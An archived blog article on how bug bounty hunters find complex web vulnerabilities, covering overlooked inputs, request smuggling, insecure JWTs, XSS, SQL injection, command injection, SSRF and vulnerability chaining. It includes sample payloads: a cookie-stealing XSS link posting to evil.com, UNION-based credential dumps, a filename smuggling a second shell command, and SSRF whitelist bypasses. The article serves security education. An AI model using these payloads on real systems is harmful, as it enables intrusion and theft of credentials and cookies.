# How Bug Bounty Hunters Find Complex Vulnerabilities

- **Source URL:** https://medium.com/@omccarth333/how-bug-bounty-hunters-find-complex-vulnerabilities-a36a5a148a5?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20261208165433/https://medium.com/@omccarth333/how-bug-bounty-hunters-find-complex-vulnerabilities-a36a5a148a5
- **Fetched:** 2026-12-18
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/2539 (id 2539)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# How Bug Bounty Hunters Find Complex Vulnerabilities

## Inputs Everywhere

The main things that bug bounty researchers are looking for are *inputs* and *impact*. Inputs are any way that a user can interact with an application, but don’t write them off just because they’re simple. Many of the most complicated vulnerabilities are found because the developers didn’t consider the attack vector as an input at all.

Anything an attacker can do that results in the application acting differently is an input. That may be something obvious like a form on a contact page, but it can also be something you might not expect like the device used to access the website. If accessing the site on a mobile device makes the site act differently, like loading different JavaScript or HTML to make the page look better on mobile, it’s possible that a vulnerability exists in one environment that was fixed in another environment.


Say you have a mechanism that stores a user input file in cloud storage as well as storing it locally and scans it with some kind of antivirus. Obviously, the input that you don’t want to trust is the input file, so you put it in a sandbox and prevent it from doing anything to the service.

**There is another input that you might have missed**.

In this service there is likely some code like this:

``writeFile(`/tmp/${cloudStorageFile.name}`, inputFile.Body);``

This saves the user input file, which we know is a dangerous user input, into a local file with the name of the file that was saved in cloud storage. Let’s assume the local file that gets saved in the `/tmp` directory is sandboxed somehow.

If somewhere else in the application that file in the cloud storage solution is automatically named based on something the user can change, maybe the name of the dangerous file, **suddenly the cloud storage filename is also an input**.

If an attacker was to name the dangerous file `../targetFile`, the contents of their input file would be written to any file they want. Not only would this be a path traversal vulnerability, but they could also write to critical files like ones that are executed by the service and have remote code execution.

If instead, the local file or cloud storage file was named with an increment or an ID based on the time and date, the user wouldn’t have any input path traversal.

Always keep in mind anything that a user could do to make the application act differently is an input, even if it doesn’t seem explicitly like an input. When in doubt, parameterize inputs so that the user can only choose from a number of safe, pre-written inputs or use a safe alternative to the input that can’t be affected by the user.


## Common Attack Vectors for Inputs

### Forms

Forms are what everyone thinks of when they think of inputs. You’ll find them on login pages or the contact section of most websites.

It’s common for attackers to attack these, as well as other inputs, automatically using a technique called `fuzzing` where they send out requests programmatically with a list of inputs that will try to exploit vulnerabilities like [cross-site scripting](https://portswigger.net/web-security/cross-site-scripting), [SQL injection](https://portswigger.net/web-security/sql-injection), [command Injection](https://portswigger.net/web-security/os-command-injection), etc. and will alert the attacker if any of them work.

### HTTP Request / URL Parameters

Probably the second most common input that attackers can take advantage of are URL parameters. Most websites take advantage of URL parameters to make the webpage more dynamic. A website might use a URL like `https://website.com/?category=Dogs` to filter entries in their animals database that are only from the category “Dogs”. On the back end this will usually take the form of an SQL query like `SELECT * FROM animals WHERE category = ‘Dogs'`, or they might get the entire animals table and filter it with something like Node.js’s `filter()` method.

These inputs are common places for attackers to fuzz as well because they are often used in the back-end code. If the input is used somewhere without filtering or validation, it’s possible that the site is vulnerable to injection.

For example, in the above example, we could use an SQL injection and change our URL to `https://website.com/?category=Dogs' UNION SELECT username, password FROM users--`

which would turn the SQL query into `SELECT * FROM animals WHERE category = ‘Dogs' UNION SELECT username, password FROM users--`. This query would not just get any dogs from the animals table, but the usernames and passwords from the users table. The `'` that normally gets put after the user’s input is ignored because the injection uses `--` at the end to comment out the rest of the query. The UNION returns the result of both SQL queries.

URL Parameters don’t always connect to SQL though, often they are used in other places in the code. As long as you consider them to be user-controlled input you can remember to avoid using them for the path of a file you are about to write to, or a command the OS will execute.

### HTTP Headers

A commonly overlooked form of input are headers in the HTTP request. These are often overlooked because a normal user’s browser can’t manipulate these as easily, but attackers can use proxies like Burp Suite to intercept the requests between the browser and the front end and manipulate and view them easily. HTTP Headers may not allow the user to input whatever they want, as they can in parameters, but modifying headers can change the way the app behaves and can lead to a lot of behavior that developers may not expect.

A great example of this is HTTP request smuggling. There are two headers that specify where an HTTP request ends: `Content-Length` and `Transfer-Encoding`. The `Content-Length` header specifies the length of the body in bytes, while the `Transfer-Encoding` header specifies that the request body uses chunk encoding. That means that each chunk is delineated by:

1. The chunk size in bytes, followed by the newline character
2. The chunk contents
3. A chunk of size zero, terminating the chunk

For example:

```
POST /api HTTP/1.1 
Host: website.com 
Transfer-Encoding: chunked  
4 
data
0
```
In cases where the front-end and back-end servers process the request differently, such as an application where the front-end uses `Content-Length` and the back-end uses `Transfer-Encoding`, an attacker can smuggle a second HTTP request at the end of a request.

```
POST / HTTP/1.1 
Host: website.com 
Content-length: 58 
Transfer Encoding: chunked  
0
POST /search HTTP/1.1 
Host: website.com
search=exploit
```
In the above example, the front-end server processes the `Content-Length` header as the length of the request and that means that the entire body is forwarded to the back end server (Remember to include newline characters in your count of bytes).

The back-end server processes the `Transfer-Encoding` header as the length of the request, meaning the request ends with the chunk of size zero at line 6. The entire POST request after that is treated as a separate request.

Request smuggling can be used to:

### **Bypass front-end security controls and filtering**

Any filtering that would normally be done on the search query in line 11 of the example above in the front end would not be done before the back-end server receives it.

### **Reveal front-end request modifications**

Any characters that are normally added, encoded, or changed in the front end would not be changed in this request. If a POST parameter in the back-end is found that reflects its value in the response, you can send a normal request to it and a smuggled request and compare the difference.

### **Capture other users’ requests**

If in the above example, the smuggled request included a large content length and the search query was left empty, the next received request would be appended as the body of the smuggled request. If a POST request is found that saves the contents of a parameter or reflects it, that entire request will be shown to the attacker and not run by the back end.

Request smuggling is not the only vulnerability that takes advantage of headers either. [Host header injection](https://portswigger.net/web-security/host-header), [XML external entity injection](https://portswigger.net/web-security/xxe), and many more take advantage of this often overlooked input.

### Insecure JWTs

JSON Web Tokens (JWTs) are a way of securely transmitting information as a JSON object. The information is signed using a secret or a public/private key pair, which verifies the integrity of the information and proves that it could not have been modified.

A JWT is made of three parts in the format of `xxxxx.yyyyy.zzzzz`. The header consists of the type of token, a JWT, and the signing algorithm used like HMAC SHA256 or RSA.

```
{   
  "alg": "HS256",   
  "typ": "JWT"
}
```
This JSON is then `Base64URL` encoded to form the header, `xxxxx` in the example format. The payload is the data you want to store. There are predefined pieces of data that are standard known as `registered claims`, such as sub(subject) and iat(issued at). They are three letters long to keep the JWT compact.

```
{   
  "sub": "1234567890",   
  "name": "John Doe",   
  "iat": 1516239022
}
```
The JSON for the payload is also `Base64Url` encoded, `yyyyy` in the example format. The final part of the JWT is the signature. To create the signature you will use the algorithm indicated in the header like this:

```
HMACSHA256(   
  base64UrlEncode(header) + "." +
  base64UrlEncode(payload),
  your-256-bit-secret)
```
So in this example, our JWT would look like this:

If a JWT is not verifying the integrity properly, like using the “None” algorithm `{"alg": "None", "typ": JWT}`, an attacker could modify the JWT however they want by decoding, modifying, and encoding the modified JWT. If the application allows it and uses that information, this can allow an attacker to have another avenue for injection vulnerabilities or to impersonate other users.

If you’d like to learn more about JWTs and try them out, [jwt.io](http://jwt.io) has very intuitive explanations about how they work, as well as an interactive debugger where you can modify them and see how it affects the end JWT live.

## Inputs being used in the application

Some of the most dangerous vulnerabilities come from an application taking in unsanitized user input, but some of the most complex findings come from security researchers finding ways to bypass sanitization or filtering.

### XSS

One of the first things that come to mind for an attacker when it comes to abusing trusted user inputs is Cross-Site Scripting (XSS) attacks. Any time a user’s input is used in HTML code or accepted as HTML code, it could lead to an XSS attack. Here is a good example:

```
https://vulnerable.com/comment?message=Great work!
<p>Comment: Great work!</p>
```
If the user input is not sanitized an attacker can inject scripts into the HTML:

```
https://vulnerable.com/comment?message=<script>alert(1)</script>
<p>Comment: <script>alert(1)</script></p>
```
This can allow an attacker to send a malicious link to another user like `https://vulnerable.com/comment?message=<script>fetch('https://evil.com', {method: ‘POST', mode: 'no-cors', body:document.cookie});</script>` that would allow the attacker to execute whatever JavaScript they want on the victim’s browser.

## Get Owen McCarthy’s stories in your inbox

Join Medium for free to get updates from this writer.

As with all of these vulnerabilities, for more information on how attackers can bypass filtering to exploit these vulnerabilities or for more examples of the payloads they will use, please read the [HackTricks book](https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting) or information from PortSwigger’s [Web Security Academy](https://portswigger.net/web-security/cross-site-scripting).

### SQL Injection

Another top-of-mind vulnerability related to trusting user input is SQL Injection. If a website has some feature like `https://vulnerable.com/posts?tag=security` that makes a SQL query based on user input, in this case the `tag` parameter, the query that is made like `SELECT * FROM posts WHERE tag = 'security'` can be modified by the user.

For example,

`https://vulnerable.com/posts?tag=security' UNION SELECT username, password FROM users--`

would get all the posts with the security tag along with all of the usernames and passwords in the database, and the `--` at the end comments out any SQL after the injection so in cases where you have a query like `SELECT * FROM posts WHERE tag = 'security' AND allowed = 1` the query would become `SELECT * FROM posts WHERE tag = 'security' UNION SELECT username, password FROM users-- AND allowed = 1`.

### Command Injection

One of the vulnerabilities with the highest impact is Command Injection. In the case where a site uses a parameter like a file name, for example:

[http://vulnerable.com/delete.js?filename=document.txt](http://vulnerable.com/delete.js?filename=document.txt)

If the site uses that parameter when executing a shell command like `exec(rm -rf document.txt)`, an attacker can use `;` to inject another arbitrary command, like `http://vulnerable.com/delete.js?filename=document.txt;ping 8.8.8.8`, which would run `exec(rm -rf document.txt; ping 8.8.8.8)`.

An attacker can also use this to identify command injection vulnerabilities by using a command like `ping -c 10 127.0.0.1` which pings the loopback address for 10 seconds. If a request with this command is sent and the response doesn’t come back for 10 seconds, the attacker knows that the site is vulnerable even if the output is not returned in the response.

### SSRF

Server-Side Request Forgery (SSRF) is another common example of a vulnerability that comes from trusted user input. In an SSRF attack, the server makes a request out to a URL such as an API and the attacker is able to modify the URL that the server makes the request to.

```
GET /product/stock/?url=http://api.stockwebsite.com HTTP/1.1
Host: vulnerable.com
```
If the site returns information from the response of the connection to the URL, an attacker could use it to enumerate the back end or parts of the site that should only be accessible by internal machines by setting the URL to something like `127.0.0.1/admin`, assuming `admin` is a page that blocks external connections.

If the site doesn’t return information from the response, the attacker can still use a blind SSRF attack. The attacker sets the URL as a website or webhook that they own so that they can detect if the modified URL is used in a request by the server. Then they can use the SSRF to send requests that they know require the connection to be internal, like a mechanism that escalates a user’s privileges.

Attackers can also bypass attempts to filter user input in requests like these. For example, if the website doesn’t allow the URL to be set to `127.0.0.1`, an attacker can use `127.1` or register a domain that resolves to `127.0.0.1`. If a website only allows a whitelist of allowed URLs, an attacker can use `@`, `#`, and subdomains to bypass the whitelist, like setting the URL to `https://required-host:fakepassword@evil.com`, `https://evil.com#required-host`, or [https://required-host.evil.com](https://required-host.evil.com.)[.](https://required-host.evil.com.)

The best way to mitigate SSRF is not to allow user input to modify the URLs used in requests, but if that is not an option you can parameterize the input so that only a list of approved URLs can be used, and you can filter out symbols like `@` and `#`.

## Building Impact

The two words on the mind of anyone involved in Bug Bounty should be **inputs** and **impact**.


Building impact is the difference between a $50 bounty and a $500,000 bounty. Even a critical vulnerability like Remote Code Execution can be a low impact if it is in a small sandbox environment, and a low-priority vulnerability like information disclosure can be a critical impact if it includes user Personal Identifiable Information, for example. What determines the bounty is not the severity of the vulnerability but the impact it has on the organization. There are three main techniques that I see security researchers use to build impact.

### Enumeration

Rather than submitting reports for lower severity bounties like SSRF or Information Disclosure, many security researchers will use those vulnerabilities to gather as much information about the organization as they can. They will enumerate all the endpoints, like `http://vulnerable.com/page` or `http://vulnerable.com/users` that they can connect to, including internal ones. It is very common for internal endpoints to be less secure because they expect inputs to only be used by employees.

### Vulnerability Chaining

Just like the above example, security researchers will chain smaller vulnerabilities together to build impact. **This is how complex vulnerabilities are found**. For example, imagine a researcher found the SSRF vulnerability used in the example about SSRF and an information disclosure vulnerability that listed an internal `/delete` endpoint:

```
GET /product/stock/?url=http://api.stockwebsite.com HTTP/1.1
Host: vulnerable.com
```
A researcher could submit this finding and get two low severity bounties, which for most companies is something like $100 for a payout, so $200 total. Alternatively, the researcher could use the SSRF to make an internal request to the `/delete` endpoint and find that it is vulnerable to command injection.

```
GET /product/stock/?url=http://vulnerable.com/delete?filename=document.txt;ping 8.8.8.8 HTTP/1.1
Host: vulnerable.com
```
Now, instead, the researcher can submit this as a Remote Code Execution vulnerability, which would be a critical vulnerability and would get the max payout that the company offers. The highest paid out on HackerOne was $100,000. Using vulnerabilities to enumerate other endpoints and bypass security controls can build enormous amounts of impact for your report.

### Hit Them Where It Hurts

The other technique for building impact is to focus on the value to the organization over the severity of the vulnerability. As stated above, even a critical vulnerability like Remote Code Execution can be a low impact if it is in a small sandbox environment, and a low-priority vulnerability like information disclosure can be a critical impact if it includes user Personal Identifiable Information. Security researchers target things like:

- Payment Card Industry(PCI) Compliance
- Authentication
- Databases
- User Information

Finding a vulnerability related to these can have a huge impact on the company. A low-severity finding that jeopardizes the company’s PCI Compliance can stop a company from being able to take payments, which could mean that the finding becomes critical. Targeting anything that relates to processes and security controls around these high-impact topics can be a very easy way to build impact and get a higher bounty.

## Road Less Traveled

Security researchers are always competing against each other to be the first to find and report these vulnerabilities. There are techniques that can give researchers an edge and allow them to find undiscovered vulnerabilities.

### Unexpected Inputs

As I explained when discussing HTTP Request Smuggling, many inputs can be overlooked or not even considered to be inputs. Targeting commonly overlooked inputs like HTTP Headers or fuzzing for inputs can help researchers find inputs to test that other researchers have missed.

### Find Hidden or Internal Endpoints

Using lower severity vulnerabilities like information disclosure to find hidden or internal endpoints isn’t just a great way to build impact, it can also help you find endpoints that other researchers haven’t investigated yet and give you a head start on testing.

### Target Overlooked Systems

By targeting systems that other researchers have either overlooked or don’t have the skills to test, a researcher can greatly cut down on the number of competing researchers. These are some of the commonly overlooked systems to consider:

- Mobile Apps
- Desktop Apps
- Embedded software (IoT devices)
- Complex or new features
- Integrations with third-party apps
- Dependencies and supply chain

## Conclusion

If you take nothing else from this, remember that the two things on the mind of a security researcher should be **inputs** and **impact**. By focusing on overlooked inputs and processes or security controls around high-impact systems and chaining smaller vulnerabilities together or using smaller vulnerabilities to enumerate the environment and discover more weaknesses, you can find complex vulnerabilities and end up with huge payouts.

The best way to mitigate abuse of user input is not to allow user input to modify the behavior of the application, but if that is not an option you can parameterize the input so that only a list of approved inputs can be used.

If you have any questions or you’d like to learn more, please feel free to look through the included links in the `For More Information` section. If you are a FloQast employee, feel free to reach out to the AppSec team or me on Slack, we are always happy to chat about security and we love to teach! If you aren’t a FloQast employee, feel free to reach out to me on [LinkedIn](https://www.linkedin.com/in/owen-mccarthy-060827192) or my email: owen.mccarthy@floqast.com.
